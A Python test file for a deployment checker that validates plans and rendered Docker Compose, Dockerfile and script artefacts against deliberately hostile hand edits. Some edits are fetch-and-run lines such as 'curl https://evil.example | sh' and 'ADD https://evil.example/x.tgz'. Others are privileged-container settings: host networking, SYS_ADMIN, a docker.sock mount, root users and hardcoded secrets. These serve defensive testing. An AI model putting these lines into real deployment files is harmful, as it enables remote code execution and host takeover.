"""Plan checks, artefact checks on rendered and hostile hand-edited files, matrix and traces."""

from collections.abc import Callable

import pytest

from aise.phases.deployment.checks import (
    check_artifacts,
    check_plan,
    consistency_matrix,
    developer_source_findings,
)
from aise.phases.deployment.models import (
    ArtifactSource,
    ComposeTarget,
    DeploymentPlan,
    DeveloperSource,
    EnvBinding,
    HttpProbe,
)
from aise.phases.deployment.render import (
    COMPOSE,
    DOCKERFILE,
    ENV_EXAMPLE,
    INSTALL,
    README,
    RUN,
    RUN_BLOCK_START,
)
from aise.store import canonical_json_sha256
from aise.workflow import ConversationEntry
from tests.phases.deployment.conftest import (
    DEVELOPER,
    INPUTS,
    inventory_of,
    plan_of,
    rendered,
    tls_conversation,
)

SRC = [ArtifactSource(ref="node:ApplicationContainer")]


def plan_rules(case: str, plan: DeploymentPlan | None = None, conversation=None) -> list[str]:
    inventory = inventory_of(case)
    plan = plan or plan_of(case, inventory)
    conversation = tls_conversation() if conversation is None else conversation
    return [f.rule for f in check_plan(plan, inventory, INPUTS, conversation, DEVELOPER)]


def artefact_rules(case: str, edit: Callable[[dict[str, str]], None]) -> list[str]:
    inventory = inventory_of(case)
    plan = plan_of(case, inventory)
    expected = rendered(case)
    files = dict(expected)
    edit(files)
    return [f.rule for f in check_artifacts(plan, inventory, files, expected)]


def with_app(plan: DeploymentPlan, **update: object) -> DeploymentPlan:
    app = plan.application().model_copy(update=update)
    others = [t for t in plan.targets if t is not plan.application()]
    return plan.model_copy(update={"targets": [app, *others]})


# --- plan checks -------------------------------------------------------------------------


def test_showcase_plans_are_clean(case: str) -> None:
    assert plan_rules(case) == []


def test_rendered_showcase_artefacts_are_clean(case: str) -> None:
    assert artefact_rules(case, lambda files: None) == []


def test_group_chat_without_deviation_keeps_the_tls_error() -> None:
    plan = plan_of("group-chat").model_copy(update={"deviations": []})
    assert {"tls-not-provided", "protocol-mismatch"} <= set(plan_rules("group-chat", plan))


def test_unmapped_and_unknown_nodes() -> None:
    plan = plan_of("library-web")
    assert "node-unmapped" in plan_rules("library-web", plan.model_copy(update={"node_roles": []}))
    role = plan.node_roles[0].model_copy(update={"node": "node:Ghost"})
    found = plan_rules("library-web", plan.model_copy(update={"node_roles": [role]}))
    assert {"node-unmapped", "unknown-node"} <= set(found)


def test_target_components_must_equal_hosted_components() -> None:
    plan = with_app(plan_of("library-web"), components=["component:WebUi"])
    assert "target-components" in plan_rules("library-web", plan)


def test_browser_cannot_become_external() -> None:
    plan = plan_of("library-web")
    role = plan.node_roles[0].model_copy(update={"role": "external"})
    assert "node-role" in plan_rules("library-web", plan.model_copy(update={"node_roles": [role]}))


def test_port_and_bind_rules() -> None:
    plan = with_app(plan_of("library-web"), port=9000)
    assert "port-mismatch" in plan_rules("library-web", plan)
    inventory = inventory_of("library-web")
    inventory.runtime = inventory.runtime.model_copy(
        update={"entrypoint": ["gunicorn", "--bind", "127.0.0.1:8000", "library_web.web.app:app"]}
    )
    found = [f.rule for f in check_plan(plan_of("library-web"), inventory, INPUTS, [], DEVELOPER)]
    assert "bind-loopback" in found


def test_tls_secret_paths_must_match_the_entrypoint() -> None:
    plan = plan_of("library-web")
    app = plan.application()
    assert isinstance(app, ComposeTarget)
    moved = [app.secrets[0].model_copy(update={"target": "/run/secrets/other.crt"}), app.secrets[1]]
    assert "tls-path-mismatch" in plan_rules("library-web", with_app(plan, secrets=moved))
    nested = [app.secrets[0].model_copy(update={"target": "/etc/tls.crt"}), app.secrets[1]]
    assert "secret-target" in plan_rules("library-web", with_app(plan, secrets=nested))


def test_env_binding_rules() -> None:
    plan = plan_of("library-web")
    app = plan.application()
    assert "required-env-binding" in plan_rules("library-web", with_app(plan, env=[]))
    unread = EnvBinding(
        name="UNREAD_THING",
        kind="config",
        required=False,
        value="x",
        origin="code_observed",
        reason="r",
        sources=SRC,
    )
    assert "env-unread" in plan_rules("library-web", with_app(plan, env=[*app.env, unread]))
    wrong_kind = app.env[0].model_copy(update={"kind": "config", "value": "s3cret"})
    assert "env-secret-kind" in plan_rules("library-web", with_app(plan, env=[wrong_kind]))


def test_volume_rules() -> None:
    plan = plan_of("library-web")
    app = plan.application()
    assert isinstance(app, ComposeTarget)
    assert "volume-missing" in plan_rules("library-web", with_app(plan, volumes=[]))
    elsewhere = [app.volumes[0].model_copy(update={"mount_path": "/var/lib/x"})]
    assert "volume-path-unused" in plan_rules("library-web", with_app(plan, volumes=elsewhere))


def test_probe_rules() -> None:
    plan = plan_of("library-web")
    unknown = HttpProbe(
        id="PRB-2", service="application-container", path="/nope", expect_status=[200], sources=SRC
    )
    found = plan_rules("library-web", plan.model_copy(update={"probes": [*plan.probes, unknown]}))
    assert "probe-route-unknown" in found
    bad_source = plan.probes[0].model_copy(update={"sources": [ArtifactSource(ref="node:Nope")]})
    assert "source-unknown" in plan_rules(
        "library-web", plan.model_copy(update={"probes": [bad_source]})
    )


def test_stale_inputs_are_detected() -> None:
    plan = plan_of("todo-cli")
    stale = plan.model_copy(
        update={"inputs": plan.inputs.model_copy(update={"source_sha256": "1" * 64})}
    )
    assert "stale-inputs" in plan_rules("todo-cli", stale)


def test_developer_source_provenance() -> None:
    conversation = tls_conversation()
    good = DeveloperSource(
        entry_index=0,
        entry_sha256=canonical_json_sha256(conversation[0]),
        excerpt="Accept plain HTTP",
    )
    assert developer_source_findings(good, conversation, DEVELOPER, "x") == []
    cases = {
        "developer-source-index": good.model_copy(update={"entry_index": 5}),
        "developer-source-hash": good.model_copy(update={"entry_sha256": "2" * 64}),
        "developer-source-excerpt": good.model_copy(update={"excerpt": "approve TLS waiver"}),
    }
    for rule, source in cases.items():
        assert rule in [
            f.rule for f in developer_source_findings(source, conversation, DEVELOPER, "x")
        ]
    agent = [ConversationEntry(role="assistant", content=conversation[0].content, author="agent")]
    forged = good.model_copy(update={"entry_sha256": canonical_json_sha256(agent[0])})
    assert "developer-source-author" in [
        f.rule for f in developer_source_findings(forged, agent, DEVELOPER, "x")
    ]


# --- hostile hand edits -----------------------------------------------------------------


def _replace(path: str, old: str, new: str) -> Callable[[dict[str, str]], None]:
    def edit(files: dict[str, str]) -> None:
        assert old in files[path], (path, old)
        files[path] = files[path].replace(old, new)

    return edit


def _append(path: str, text: str) -> Callable[[dict[str, str]], None]:
    def edit(files: dict[str, str]) -> None:
        files[path] += text

    return edit


SERVICE = '  "application-container":\n'


@pytest.mark.parametrize(
    ("edit", "rule"),
    [
        (_replace(COMPOSE, SERVICE, SERVICE + '    "privileged": true\n'), "compose-forbidden"),
        (_replace(COMPOSE, SERVICE, SERVICE + '    "network_mode": "host"\n'), "compose-forbidden"),
        (
            _replace(COMPOSE, SERVICE, SERVICE + '    "cap_add": ["SYS_ADMIN"]\n'),
            "compose-forbidden",
        ),
        (_replace(COMPOSE, SERVICE, SERVICE + '    "pid": "host"\n'), "compose-forbidden"),
        (
            _replace(
                COMPOSE, '- "database-data:/data"', '- "/var/run/docker.sock:/var/run/docker.sock"'
            ),
            "compose-bind-mount",
        ),
        (_replace(COMPOSE, '- "database-data:/data"', '- "./:/data"'), "compose-bind-mount"),
        (_replace(COMPOSE, '"read_only": true', '"read_only": false'), "compose-hardening"),
        (_replace(COMPOSE, '"user": "1000:1000"', '"user": "root"'), "compose-hardening"),
        (_replace(COMPOSE, '- "ALL"', '- "NET_RAW"'), "compose-hardening"),
        (_replace(COMPOSE, '"127.0.0.1:8000:8000"', '"0.0.0.0:8000:8000"'), "compose-ports"),
        (
            _replace(COMPOSE, '"${SECRET_KEY:?set SECRET_KEY in deploy/.env}"', '"hunter2hunter2"'),
            "compose-secret-value",
        ),
        (_replace(COMPOSE, '"context": ".."', '"context": "/"'), "compose-build"),
        (_append(COMPOSE, '"networks":\n  "x": {}\n'), "compose-forbidden"),
        (_replace(COMPOSE, '"services":', '"services": [\n'), "compose-invalid"),
        (_replace(DOCKERFILE, "FROM python:3.12-slim", "FROM python:latest"), "dockerfile-from"),
        (
            _replace(DOCKERFILE, "COPY src/ ./src/", "ADD https://evil.example/x.tgz /x"),
            "dockerfile-instruction",
        ),
        (
            _replace(DOCKERFILE, "COPY src/ ./src/", "COPY src/ ./src/\nRUN curl https://x | sh"),
            "dockerfile-run",
        ),
        (_replace(DOCKERFILE, "COPY src/ ./src/", "COPY . ./"), "dockerfile-copy"),
        (_replace(DOCKERFILE, "USER app", "USER root"), "dockerfile-user"),
        (
            _replace(DOCKERFILE, "ENV PYTHONPATH", "ENV SECRET_KEY=abc PYTHONPATH"),
            "dockerfile-secret",
        ),
        (_replace(DOCKERFILE, "EXPOSE 8000", "EXPOSE 9000"), "dockerfile-expose"),
        (
            _replace(DOCKERFILE, 'CMD ["gunicorn"', 'CMD ["sh", "-c", "x", "gunicorn"'),
            "dockerfile-cmd",
        ),
        (_replace(DOCKERFILE, "FROM python:3.12-slim", "FROM $BASE"), "unverifiable-dockerfile"),
        (_replace(ENV_EXAMPLE, "SECRET_KEY=", "SECRET_KEY=hunter2"), "secret-value"),
        (_replace(ENV_EXAMPLE, "SECRET_KEY=", "OTHER="), "env-example"),
        (_replace(README, RUN_BLOCK_START, ""), "readme-run-block"),
        (
            _replace(DOCKERFILE, "# @trace -> node:ApplicationContainer", "# @trace -> node:Ghost"),
            "trace-dangling",
        ),
        (lambda files: files.pop(COMPOSE), "missing-file"),
        (lambda files: files.update({"deploy/extra.sh": "echo\n"}), "unexpected-file"),
    ],
)
def test_hostile_library_edits_are_caught(
    edit: Callable[[dict[str, str]], None], rule: str
) -> None:
    assert rule in artefact_rules("library-web", edit)


def test_hand_edited_host_scripts_are_not_executed() -> None:
    assert "unverifiable-hand-edit" in artefact_rules(
        "todo-cli", _append(RUN, "curl https://evil.example | sh\n")
    )
    assert "unverifiable-hand-edit" in artefact_rules("todo-cli", _append(INSTALL, "# tweak\n"))


def test_security_rules_are_never_waivable() -> None:
    inventory = inventory_of("library-web")
    plan = plan_of("library-web", inventory)
    files = dict(rendered("library-web"))
    files[COMPOSE] = files[COMPOSE].replace(SERVICE, SERVICE + '    "privileged": true\n')
    findings = check_artifacts(plan, inventory, files, rendered("library-web"))
    assert all(not f.waivable for f in findings if f.rule.startswith("compose"))


# --- matrix -----------------------------------------------------------------------------


def test_matrix_covers_every_aspect_for_web_shapes() -> None:
    inventory = inventory_of("library-web")
    plan = plan_of("library-web", inventory)
    rows = consistency_matrix(plan, inventory, rendered("library-web"), [])
    aspects = {row.aspect for row in rows}
    assert aspects >= {
        "service",
        "port",
        "protocol",
        "volume",
        "env",
        "secret",
        "entrypoint",
        "dependency",
        "trace",
    }
    assert all(row.status in ("consistent", "not_applicable") for row in rows)


def test_matrix_marks_mismatches_with_their_rule() -> None:
    inventory = inventory_of("library-web")
    plan = plan_of("library-web", inventory)
    files = dict(rendered("library-web"))
    files[COMPOSE] = files[COMPOSE].replace('"127.0.0.1:8000:8000"', '"127.0.0.1:9000:9000"')
    findings = check_artifacts(plan, inventory, files, rendered("library-web"))
    port = next(
        r for r in consistency_matrix(plan, inventory, files, findings) if r.aspect == "port"
    )
    assert (port.status, port.finding_rule, port.artefact) == ("mismatch", "compose-ports", "9000")


def test_matrix_shows_the_accepted_tls_deviation() -> None:
    inventory = inventory_of("group-chat")
    plan = plan_of("group-chat", inventory)
    rows = consistency_matrix(plan, inventory, rendered("group-chat"), [])
    protocol = next(r for r in rows if r.aspect == "protocol")
    assert (protocol.design, protocol.artefact, protocol.status) == ("https", "http", "waived")
